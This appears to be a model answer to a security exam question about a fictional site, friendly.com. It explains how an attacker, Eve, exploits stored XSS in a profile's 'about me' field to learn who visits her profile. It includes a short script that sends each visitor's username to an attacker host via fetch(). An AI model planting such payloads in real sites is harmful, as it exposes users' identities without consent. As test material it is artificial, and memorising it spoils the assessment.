# Answer to Question A: Privacy Violation

To discover the usernames of users visiting her profile, Eve can exploit the Cross-Site Scripting (XSS) vulnerability in the "about me" section of her profile page. Here's how she can do it:

1. **Understanding the Vulnerability**: 
   - Eve can include HTML content in the "about me" section of her profile. 
   - When other users visit her profile, this HTML content will be rendered in their browsers.

2. **Exploiting the Vulnerability**: 
   - Eve can inject a script that sends a request to a server she controls whenever a user visits her profile. 
   - This script can include the username of the visiting user in the request.

3. **Discovering Usernames**: 
   - Eve can use JavaScript to access the DOM (Document Object Model) of the page and extract the username displayed in the corner. 
   - She can then send this username to her server via an HTTP request.

4. **Example Script**: 
   - Eve can include the following script in her "about me" section:
     ```html
     <script>
       fetch('https://eve.com/log?username=' + encodeURIComponent(document.querySelector('.username').textContent));
     </script>
     ```
   - This script assumes that the username is displayed in an element with the class `username`. The exact selector may vary depending on the actual HTML structure of the page.

5. **Privacy Violation**: 
   - Whenever a user visits Eve's profile, the script will execute and send the user's username to Eve's server. 
   - Eve can then log these usernames and discover who visited her profile, violating the privacy policy of friendly.com.

By following these steps, Eve can effectively discover the usernames of users visiting her profile, demonstrating a clear privacy violation through XSS.